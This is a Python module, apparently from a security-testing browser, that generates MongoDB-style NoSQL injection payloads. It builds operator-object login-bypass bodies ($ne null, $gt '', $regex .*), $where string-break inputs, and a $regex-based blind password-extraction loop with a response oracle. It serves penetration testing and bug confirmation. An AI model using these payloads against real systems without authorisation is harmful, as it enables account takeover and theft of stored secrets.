#------------------------------------------------------------------------------
# Wyrm — wyrm/security/nosql.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""NoSQL (MongoDB-style) injection — confirmation, auth bypass and blind extraction.

A JSON API that builds a Mongo query straight from the request body is a classic NoSQL-injection target: a
string field the client is *meant* to send as ``"secret"`` can be swapped for a query **operator object**
(``{"$ne": null}``, ``{"$gt": ""}``, ``{"$regex": ".*"}``) that the driver happily evaluates. This turns a
*suspected* bug into a confirmed one the way a bug hunter does by hand, non-destructively:

1. **Operator injection.** Replace a string field with an operator object and compare the response to the
   original — a changed result (a login that now succeeds, more rows returned) means the value reaches the
   query as structure, not data.
2. **Authentication bypass.** Build the canonical login-bypass bodies (password ``{"$ne": null}`` /
   ``{"$gt": ""}``, ``$regex`` wildcard) so one click proves "log in as any user without the password".
3. **Blind extraction.** When a field is hidden (a password the API only *checks*), recover it character by
   character with ``$regex`` anchors — ``{"$regex": "^a"}`` succeeds iff the secret starts with ``a`` — the
   same boolean oracle as blind SQLi.

This module is pure logic (no Qt, no network): it builds payload bodies, edits JSON fields, and reads a
boolean oracle. The panel does the sending. Fully unit-tested.
"""
from __future__ import annotations

import json
import re

# --------------------------------------------------------------------------------------------------
# Detection + JSON field editing
# --------------------------------------------------------------------------------------------------


def is_json(headers: dict | None, body) -> bool:
    """True when the request looks like a JSON body (by Content-Type or by a leading ``{``/``[``)."""
    if not body or not isinstance(body, str):
        return False
    hdrs = headers or {}
    ct = " ".join(str(v) for k, v in hdrs.items() if str(k).lower() == "content-type").lower()
    if "json" in ct:
        return True
    b = body.lstrip()
    if not b or b[0] not in "{[":
        return False
    try:
        json.loads(body)
        return True
    except ValueError:
        return False


def parse_fields(body: str) -> list[str]:
    """Top-level string/number field names of a JSON object body (the candidate injection points), else []."""
    try:
        obj = json.loads(body)
    except (ValueError, TypeError):
        return []
    if not isinstance(obj, dict):
        return []
    return [k for k, v in obj.items() if isinstance(v, (str, int, float)) and not isinstance(v, bool)]


def set_field(body: str, field: str, value) -> str | None:
    """Return `body` with top-level `field` set to `value` (any JSON type), or None if the body isn't a JSON
    object. `value` is inserted as real JSON, so passing ``{"$ne": None}`` injects an operator object."""
    try:
        obj = json.loads(body)
    except (ValueError, TypeError):
        return None
    if not isinstance(obj, dict):
        return None
    obj[field] = value
    return json.dumps(obj)


# --------------------------------------------------------------------------------------------------
# Step 1 — operator-injection payloads
# --------------------------------------------------------------------------------------------------

#: label -> (operator object, what it does). ``$ne:null`` matches any non-null; ``$gt:""`` any string;
#: ``$regex:".*"`` anything; ``$ne:"<impossible>"`` is a TRUE control; ``$exists:true`` confirms the field.
_OPERATORS: list[tuple[str, object, str]] = [
    ("$ne null", {"$ne": None}, "Matches any record where the field is not null — the usual auth bypass."),
    ('$gt ""', {"$gt": ""}, "Matches any string value — auth bypass without knowing the value."),
    ("$regex .*", {"$regex": ".*"}, "Matches anything — auth bypass, and the basis for blind extraction."),
    ("$exists true", {"$exists": True}, "Confirms the field exists in the query (weak signal)."),
    ("$nin []", {"$nin": []}, "Not-in-empty-set — matches everything."),
]


def operator_payloads() -> list[dict]:
    """The operator-injection probes: ``{"label", "op", "note"}``. Feed each `op` to :func:`set_field`."""
    return [{"label": label, "op": op, "note": note} for label, op, note in _OPERATORS]


def string_payloads(value: str = "") -> list[dict]:
    """String-context probes for APIs that concatenate the value into a ``$where`` JS string (not pure JSON)."""
    v = value or ""
    return [
        {"label": "always-true ||", "payload": f"{v}' || '1'=='1", "note": "JS string break, always true."},
        {"label": "always-true \"", "payload": f'{v}" || "1"=="1', "note": "Double-quote variant."},
        {"label": "$where true", "payload": "1;return true;//", "note": "$where JS returns true for every doc."},
    ]


# --------------------------------------------------------------------------------------------------
# Step 2 — authentication-bypass bodies
# --------------------------------------------------------------------------------------------------

def authbypass_bodies(body: str, user_field: str, pass_field: str, username: str | None = None) -> list[dict]:
    """Canonical NoSQL login-bypass request bodies built from a captured login `body`.

    Each is ``{"label", "body", "note"}``: the password field is swapped for an operator (optionally pinning the
    username to a real account), so a success proves "log in without the password"."""
    out: list[dict] = []
    variants = [
        ("password $ne null", {"$ne": None}, "Log in as the named user without knowing the password."),
        ('password $gt ""', {"$gt": ""}, "Same, via a greater-than-empty-string match."),
        ("password $regex .*", {"$regex": ".*"}, "Same, via a wildcard regex."),
    ]
    for label, op, note in variants:
        b = body
        if username is not None:
            b = set_field(b, user_field, username) or b
        nb = set_field(b, pass_field, op)
        if nb is not None:
            out.append({"label": label, "body": nb, "note": note})
    # username-as-operator too (enumerate the first user when the username is also unvalidated)
    nb = set_field(set_field(body, user_field, {"$ne": None}) or body, pass_field, {"$ne": None})
    if nb is not None:
        out.append({"label": "both $ne null", "body": nb,
                    "note": "Neither field validated — logs in as the first user in the collection."})
    return out


# --------------------------------------------------------------------------------------------------
# Step 3 — blind extraction with $regex anchors
# --------------------------------------------------------------------------------------------------

#: default character sets to walk during extraction.
_CHARSETS: dict[str, str] = {
    "printable": ("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
                  "!@#$%^&*()-_=+[]{}|;:,.<>?/ "),
    "alnum": "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
    "hex": "0123456789abcdef",
    "lower": "abcdefghijklmnopqrstuvwxyz0123456789",
}


def charset(kind: str = "printable") -> str:
    """The character set to brute a field over (``printable`` | ``alnum`` | ``hex`` | ``lower``)."""
    return _CHARSETS.get(kind, _CHARSETS["printable"])


def regex_escape(s: str) -> str:
    """Escape `s` for safe literal use inside a MongoDB ``$regex`` (so a secret containing ``.`` or ``$``
    doesn't change the match semantics)."""
    return re.escape(s)


def prefix_pattern(prefix: str, ch: str) -> str:
    """The anchored regex that is TRUE iff the secret starts with `prefix` + `ch` (one extraction step)."""
    return "^" + regex_escape(prefix + ch)


def exact_pattern(value: str) -> str:
    """The anchored regex that is TRUE iff the secret equals `value` exactly (the terminator check)."""
    return "^" + regex_escape(value) + "$"


def regex_body(body: str, field: str, pattern: str, case_insensitive: bool = False) -> str | None:
    """A request body with `field` set to a ``$regex`` operator of `pattern` (for one extraction step)."""
    op: dict = {"$regex": pattern}
    if case_insensitive:
        op["$options"] = "i"
    return set_field(body, field, op)


def extraction_step(body: str, field: str, prefix: str, chars: str) -> list[dict]:
    """Build one extraction round: one probe body per candidate character in `chars`.

    Returns ``[{"char", "pattern", "body"}, …]``; send each and, for whichever returns the oracle's TRUE,
    append its ``char`` to `prefix` and call :func:`extraction_step` again."""
    out: list[dict] = []
    for ch in chars:
        pat = prefix_pattern(prefix, ch)
        nb = regex_body(body, field, pat)
        if nb is not None:
            out.append({"char": ch, "pattern": pat, "body": nb})
    return out


# --------------------------------------------------------------------------------------------------
# Oracle + verdicts
# --------------------------------------------------------------------------------------------------

def is_true(baseline_resp: dict, test_resp: dict, success_marker: str | None = None) -> bool:
    """Boolean oracle for a single probe.

    With a `success_marker` (a string that appears only on success, e.g. ``"Welcome"`` or a redirect target),
    TRUE = the marker is present. Otherwise fall back to a status/length differential versus the failing
    `baseline_resp`: a 2xx/3xx where the baseline failed, or a materially different body length."""
    t = test_resp or {}
    if success_marker:
        return success_marker in (t.get("text") or "")
    b = baseline_resp or {}
    ts, bs = t.get("status"), b.get("status")
    if isinstance(ts, int) and isinstance(bs, int):
        if ts != bs and 200 <= ts < 400:
            return True
    tl, bl = len(t.get("text") or ""), len(b.get("text") or "")
    return bool(bl) and abs(tl - bl) > max(16, bl * 0.1)


def verdict_operator(changed: bool) -> dict:
    """Operator injection is confirmed when the operator object changed the result."""
    return {"confirmed": bool(changed),
            "detail": ("The operator object changed the response — the field reaches the query as structure, "
                       "not data: NoSQL injection confirmed." if changed else
                       "The operator object produced the same response as the original value. The field may be "
                       "cast/validated to a string before the query, or this isn't the injectable field.")}


def verdict_bypass(bypassed: bool) -> dict:
    """Authentication bypass is confirmed when a no-password body logged in."""
    return {"confirmed": bool(bypassed),
            "detail": ("A login body with no valid password succeeded — NoSQL authentication bypass confirmed. "
                       "Report with the exact request." if bypassed else
                       "No bypass: every operator body was rejected like a wrong password. The login likely "
                       "casts the password to a string before querying (the correct fix).")}
